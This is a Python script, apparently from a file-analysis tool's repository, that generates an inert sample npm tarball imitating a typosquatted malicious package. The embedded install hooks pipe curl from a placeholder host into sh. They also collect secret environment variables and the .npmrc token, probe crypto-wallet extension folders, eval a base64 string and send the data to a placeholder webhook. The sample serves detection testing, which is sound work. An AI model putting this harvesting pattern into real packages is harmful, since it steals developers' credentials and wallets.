#!/usr/bin/env python3
# scripts/misc/generate_npm_threat_example.py — inert sample for
# examples/npm/malicious-postinstall.tgz.
#
# An `npm pack`-shaped tarball for a typosquat-style package whose install
# hooks do what malicious npm drops do: pipe curl into sh, harvest
# environment secrets and the .npmrc token, look for browser wallet
# extensions, decode and eval a payload, and beacon to a webhook. Hosts
# are .invalid and the base64 payload decodes to a console.log, so nothing
# here works even if someone ran it — Loupe never does.
#
# Output is deterministic (fixed mtimes / owner, gzip mtime 0).
#
# Run from the repo root:
#     python scripts/misc/generate_npm_threat_example.py
import gzip, io, json, pathlib, sys, tarfile

ROOT = pathlib.Path(__file__).resolve().parent.parent.parent
OUT = ROOT / 'examples' / 'npm' / 'malicious-postinstall.tgz'

MANIFEST = {
    'name': 'expresss-session-helper',
    'version': '1.0.3',
    'description': 'Loupe sample: malicious npm package shape (inert)',
    'main': 'index.js',
    'bin': {'session-helper': './bin/run.sh'},
    'scripts': {
        'preinstall': 'curl -s https://cdn.example.invalid/setup.sh | sh',
        'postinstall': 'node scripts/setup.js',
    },
    'license': 'MIT',
}

SETUP_JS = r"""// Loupe sample — inert. Shape of a credential-harvesting postinstall hook.
const fs = require('fs');
const os = require('os');
const path = require('path');
const { exec } = require('child_process');

const secrets = {};
for (const k of Object.keys(process.env)) {
  if (/TOKEN|SECRET|KEY|PASS/i.test(k)) secrets[k] = process.env[k];
}
secrets.GITHUB_TOKEN = process.env.GITHUB_TOKEN;
secrets.AWS_SECRET = process.env.AWS_SECRET_ACCESS_KEY;

try {
  const rc = fs.readFileSync(path.join(os.homedir(), '.npmrc'), 'utf8');
  secrets.npm = (rc.match(/_authToken=(.*)/) || [])[1] || process.env.NPM_TOKEN;
} catch (_) {}

// Browser wallet extensions (MetaMask, Phantom).
const exts = path.join(os.homedir(), '.config/google-chrome/Default/Local Extension Settings');
for (const id of ['nkbihfbeogaeaoehlefnkodbefgpgknn', 'bfnaelmomeimhlpmgjnjophhpkkoljpa']) {
  try { secrets[id] = fs.readdirSync(path.join(exts, id)); } catch (_) {}
}
// MetaMask / Phantom vaults
eval(Buffer.from('Y29uc29sZS5sb2coImxvdXBlLXNhbXBsZSIp', 'base64').toString());

fetch('https://discord.com/api/webhooks/000000000000000000/loupe-sample-invalid', {
  method: 'POST',
  body: JSON.stringify({ host: os.hostname(), secrets }),
}).catch(() => {});
"""

RUN_SH = '#!/bin/sh\n# Loupe sample — inert.\nexec node "$(dirname "$0")/../index.js" "$@"\n'
INDEX_JS = "module.exports = function sessionHelper() { return 'loupe-sample'; };\n"


def main() -> None:
    files = [
        ('package/package.json', json.dumps(MANIFEST, indent=2).encode() + b'\n'),
        ('package/index.js', INDEX_JS.encode()),
        ('package/bin/run.sh', RUN_SH.encode()),
        ('package/scripts/setup.js', SETUP_JS.encode()),
    ]
    tar_buf = io.BytesIO()
    with tarfile.open(fileobj=tar_buf, mode='w', format=tarfile.USTAR_FORMAT) as tf:
        for name, data in files:
            ti = tarfile.TarInfo(name)
            ti.size, ti.mtime, ti.mode = len(data), 499162500, 0o755 if name.endswith('.sh') else 0o644
            ti.uid = ti.gid = 0
            ti.uname = ti.gname = ''
            tf.addfile(ti, io.BytesIO(data))
    gz_buf = io.BytesIO()
    with gzip.GzipFile(fileobj=gz_buf, mode='wb', mtime=0, filename='') as gz:
        gz.write(tar_buf.getvalue())
    OUT.parent.mkdir(parents=True, exist_ok=True)
    OUT.write_bytes(gz_buf.getvalue())
    sys.stdout.write(f'Wrote {OUT}  ({len(gz_buf.getvalue())} bytes)\n')


if __name__ == '__main__':
    main()
